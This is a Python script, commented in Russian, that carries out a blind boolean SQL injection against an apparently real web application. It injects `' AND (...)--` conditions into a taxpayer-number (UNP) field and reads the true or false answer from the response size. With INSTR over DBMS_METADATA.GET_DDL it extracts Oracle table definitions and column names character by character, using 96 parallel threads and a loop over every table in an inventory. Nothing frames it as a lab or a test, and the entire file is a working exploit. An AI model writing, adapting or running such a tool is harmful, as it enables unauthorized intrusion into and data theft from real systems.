"""Поимённое чтение колонок таблиц из DDL (параллельные раунды).

Канал — условие в поле УНП в форме `100682474' AND (<cond>)--`: план
приложения остаётся на индексе UNP, поэтому полный просмотр таблицы не
делается, условие получает весь лимит поля (100 байт), ответ приходит за
~0.2 с. Истина — 107 байт с `//OK[`, ложь — 153 байта без него.

Два примитива (только INSTR — он надёжно работает над CLOB):

* `INSTR(ddl,буква,P)=P` — символ в позиции P равен букве;
* `INSTR(ddl,буква,P) BETWEEN P AND M` — следующее вхождение буквы не
  дальше M. Предикат монотонен по M, поэтому позиция ищется двоичным
  поиском.

Раскладка работы:

1. Для каждой таблицы позиции кавычек DDL: сначала открывающая скобка
   (начало списка колонок), затем прыжки к следующей кавычке. Прыжки
   внутри таблицы последовательны, но таблицы идут параллельно.
2. Имена колонок — пары кавычек после заголовка (`"СХЕМА"."ТАБЛИЦА"`).
   Символы читаются раундами по кандидатам: раунд — один символ-кандидат
   сразу для всех ещё непрочитанных позиций, так что запросов ровно
   столько, сколько нужно, а раундов — единицы.

    python3 ddl_scan.py REESTRFL_RN 7       # одна таблица
    python3 ddl_scan.py --all                # все таблицы инвентаря
"""
import json
import os
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'

UNP = '100682474'
LIMIT = 100
EMPTY_OK = 107
FALSE_OK = 153
WORKERS = 96
RATE = 200.0

# Порядок кандидатов: сначала частые буквы верхнего регистра, потом
# подчёркивание и цифры, потом строчные. Регистр не чередуется — иначе
# ранг каждой буквы удваивается и число раундов растёт вдвое.
FREQ = 'INCDASATERUKLMBGVFOHPWYJXQZ'
ORDER = list(FREQ) + ['_'] + [str(d) for d in range(10)] + list(FREQ.lower())
ORDER += [chr(c) for c in range(32, 127) if chr(c) not in ORDER]

_LOCK = threading.Lock()
_NEXT = [0.0]


def gate():
    with _LOCK:
        now = time.time()
        if _NEXT[0] < now:
            _NEXT[0] = now
        _NEXT[0] += 1.0 / RATE
        delay = _NEXT[0] - time.time()
    if delay > 0:
        time.sleep(delay)


def payload_for(cond):
    value = "%s' AND (%s)--" % (UNP, cond)
    raw = value.encode('cp1251', 'replace')
    if len(raw) > LIMIT:
        raise ValueError('payload %d B > %d B: %s' % (len(raw), LIMIT, cond))
    return raw


def truth(cond):
    """Один бит: истина — 107 байт с //OK[."""
    for _ in range(3):
        gate()
        st, data = post_raw(payload_for(cond))
        text = data.decode('utf-8', 'replace')
        if '//OK[' in text:
            return True
        if len(data) == FALSE_OK:
            return False
        time.sleep(0.2)
    return False


def probe_batch(conds, workers=WORKERS):
    """Параллельный раунд проб."""
    if not conds:
        return []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        return list(pool.map(truth, conds))


def ddl_of(table):
    return "DBMS_METADATA.GET_DDL('TABLE','%s')" % table


def has_cond(ddl, char):
    """Есть ли символ в DDL."""
    return "INSTR(%s,'%s')>0" % (ddl, char)


def pos_cond(ddl, char, start, hi):
    """Первое вхождение char начиная со start не дальше hi.

    Компактная форма: INSTR возвращает саму позицию, поэтому сравнение
    «не дальше hi» не требует BETWEEN и экономит байты payload — иначе
    длинные имена таблиц не помещаются в лимит поля.
    """
    return "INSTR(%s,'%s',%d)<=%d" % (ddl, char, start, hi)


def char_cond(ddl, pos, char):
    """Символ в позиции pos равен char."""
    return "INSTR(%s,'%s',%d)=%d" % (ddl, char, pos, pos)


# ------------------------------------------------------- поиск кавычек

def plan_quotes(ddl, ncols, window=500, limit=9000):
    """Позиции кавычек DDL сканированием позиций.

    Условие «в позиции p стоит кавычка» помещается в лимит поля при любом
    имени таблицы, тогда как сравнение «не дальше позиции» требует формы
    BETWEEN и для длинных имён уже не помещается.
    """
    quotes = []
    q = 1
    while q < limit and len(quotes) < 2 * ncols + 8:
        positions = list(range(q, q + window))
        res = yield [char_cond(ddl, p, '"') for p in positions]
        hits = [p for p, hit in zip(positions, res) if hit]
        if not hits and quotes:
            break
        quotes.extend(hits)
        q += window
    return quotes


def run_plans(plans, workers=WORKERS):
    """Крутит генераторы параллельно: раунд — по одной пачке от каждого."""
    active = []
    done = {}
    for key, gen in plans:
        active.append({'key': key, 'gen': gen, 'inbox': None, 'finished': False})
    while active:
        batch = []
        owners = []
        for item in active:
            if item['finished']:
                continue
            try:
                conds = item['gen'].send(item['inbox'])
            except StopIteration as exc:
                done[item['key']] = exc.value
                item['finished'] = True
                continue
            batch.extend(conds)
            owners.append((item, len(conds)))
        if not batch:
            break
        results = probe_batch(batch, workers)
        pos = 0
        for item, n in owners:
            item['inbox'] = results[pos:pos + n]
            pos += n
        active = [it for it in active if not it['finished']]
    return done


# ------------------------------------------------------- чтение символов

def read_names(ddl_map, spans_map, order=None, workers=WORKERS):
    """Читает символы имён; раунд — один кандидат сразу по всем позициям."""
    order = order or ORDER
    pending = {}
    for key, spans in spans_map.items():
        ddl = ddl_map[key]
        for start, length in spans:
            for off in range(length):
                pending[(key, start + off)] = None
    rounds = 0
    for ch in order:
        todo = [k for k, v in pending.items() if v is None]
        if not todo:
            break
        conds = [char_cond(ddl_map[k[0]], k[1], ch) for k in todo]
        res = probe_batch(conds, workers)
        rounds += 1
        for k, hit in zip(todo, res):
            if hit:
                pending[k] = ch
    names = {}
    for key, spans in spans_map.items():
        row = []
        for start, length in spans:
            row.append(''.join(pending.get((key, start + off), '?') for off in range(length)))
        names[key] = row
    return names, rounds


def spans_from_quotes(quotes, ncols, table=None):
    """Пары кавычек после заголовка `CREATE TABLE "СХЕМА"."ТАБЛИЦА"` —
    это колонки. Первые четыре кавычки относятся к заголовку."""
    body = quotes[4:]
    header_ok = True
    if table and len(quotes) >= 4:
        header_ok = (quotes[3] - quotes[2] - 1) == len(table)
    spans = []
    for i in range(0, len(body) - 1, 2):
        if len(spans) >= ncols:
            break
        start = body[i] + 1
        length = body[i + 1] - body[i] - 1
        if length > 0:
            spans.append((start, length))
    return spans, header_ok


def scan(tables, out_path=None, workers=WORKERS):
    """tables: {имя: число колонок}. Возвращает {имя: [имена]}."""
    out_path = out_path or os.path.join(DATA, 'ddl_scan.json')
    ddl_map = {name: ddl_of(name) for name in tables}
    plans = [(name, plan_quotes(ddl_map[name], ncols)) for name, ncols in tables.items()]
    t0 = time.time()
    quotes = run_plans(plans, workers)
    print('позиции кавычек найдены за %.0fs: %s' % (
        time.time() - t0, {k: len(v) for k, v in list(quotes.items())[:6]}), flush=True)
    spans_map = {}
    header_ok = {}
    for name, ncols in tables.items():
        qs = quotes.get(name) or []
        spans, ok = spans_from_quotes(qs, ncols, table=name)
        spans_map[name] = spans
        header_ok[name] = ok
    names, rounds = read_names(ddl_map, spans_map, workers=workers)
    print('символы прочитаны за %d раундов, %.0fs' % (rounds, time.time() - t0), flush=True)
    result = {}
    for name, ncols in tables.items():
        row = names.get(name, [])
        result[name] = {'names': row, 'cols': ncols, 'complete': len(row) == ncols,
                        'quotes': len(quotes.get(name) or []),
                        'quotePairs': len(spans_map.get(name) or []),
                        'headerOk': header_ok.get(name, False)}
    with open(out_path, 'w', encoding='utf-8') as fh:
        json.dump({'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
                   'tables': result}, fh, ensure_ascii=False, indent=1)
    return result


def main():
    if len(sys.argv) > 1 and sys.argv[1] != '--all':
        table = sys.argv[1]
        ncols = int(sys.argv[2]) if len(sys.argv) > 2 else 0
        if not ncols:
            profile = json.load(open(os.path.join(DATA, 'schema_profile.json'), encoding='utf-8'))['tables']
            ncols = profile.get(table, {}).get('columns', 0)
        res = scan({table: ncols}, out_path=os.path.join(DATA, 'ddl_scan_one.json'))
        print(json.dumps(res, ensure_ascii=False))
        return

    inv = json.load(open(os.path.join(DATA, 'schema_tables.json'), encoding='utf-8'))
    profile = json.load(open(os.path.join(DATA, 'schema_profile.json'), encoding='utf-8'))['tables']
    tables = {name: profile.get(name, {}).get('columns', 0) for name in inv['tables']}
    out_path = os.path.join(DATA, 'ddl_scan.json')
    done = {}
    if os.path.exists(out_path):
        done = json.load(open(out_path, encoding='utf-8')).get('tables', {})
    todo = {n: c for n, c in tables.items() if not done.get(n, {}).get('complete')}
    print('таблиц к чтению: %d из %d' % (len(todo), len(tables)), flush=True)
    result = scan(todo, out_path=out_path)
    done.update(result)
    with open(out_path, 'w', encoding='utf-8') as fh:
        json.dump({'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
                   'tables': done}, fh, ensure_ascii=False, indent=1)
    ok = sum(1 for v in done.values() if v.get('complete'))
    print('готово полностью: %d из %d' % (ok, len(tables)))


if __name__ == '__main__':
    main()
